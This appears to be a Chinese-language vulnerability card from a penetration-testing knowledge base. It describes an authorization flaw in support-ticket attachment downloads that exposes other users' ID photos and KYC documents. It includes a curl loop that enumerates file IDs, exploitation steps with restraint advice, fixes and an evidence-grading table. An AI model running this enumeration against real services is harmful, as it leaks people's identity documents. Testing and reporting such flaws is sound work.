---
title: 客服工单附件越权下载（证件照 / KYC 材料）
cve: 无（业务逻辑）
severity: high
cvss: 8.2
product: 自研客服工单系统
versions: 任意
ports: 80, 443
keywords: 工单, 附件, 越权, 证件, kyc, 下载
entry: /api/support/attachment?fileId=
verified: false
sources: 公开资料整理（业务逻辑类，无 CVE）
---

## 指纹

```
GET /api/support/ticket/{id}
GET /api/support/attachment?id=123
GET /upload/kyc/2026/xx.jpg
```

## 前置条件

- 普通会员账号（能提工单/传附件）。

## PoC

```bash
# 1) 提一个带附件的工单，拿到自己的 fileId
curl -s -X POST https://target/api/support/ticket -H "Authorization: Bearer <t>" \
  -F 'title=test' -F 'file=@/tmp/a.jpg'
# 响应里的附件 id/url 记下来

# 2) 把 fileId 改成相邻值（自增/时间戳命名都试）
for i in 1001 1002 1003 1004; do
  code=$(curl -s -o /tmp/x.jpg -w '%{http_code}' "https://target/api/support/attachment?id=$i" -H "Authorization: Bearer <t>")
  echo "$i $code $(stat -c%s /tmp/x.jpg)"; file /tmp/x.jpg
done
# 判定：200 且返回别人图片（jpg/png 头）= 命中
```

## 利用步骤

1. 先确认附件 URL 是 id 还是路径（路径型试目录遍历）；
2. 小范围枚举（10 个）确认越权，别批量下载证件；
3. 命中即为"个人信息批量泄露"，写报告时只描述数量与类型；
4. 证据：一个他人附件的 HTTP 头 + 文件类型，内容打码。

## 修复与缓解

- 附件下载校验归属（ticket.user_id = token.uid 或客服角色）；
- 用不可枚举的随机 id；附件加短期签名 URL。

## 参考

- OWASP API1 BOLA；CWE-639。

## 证据与定级（通用口径）

| 证据 | 等级 | 说法 |
|---|---|---|
| 仅版本/指纹不符 | L2 | 疑似，不入结论 |
| 单条判据可复现（一次请求/命令） | L3 | 存在缺陷 |
| 取到他人数据或资金状态变化（1–2 条样例） | L4 | 可举证 |
| 取得可重复业务效果（到账/发货/登录/出款） | L5 | 可利用 |
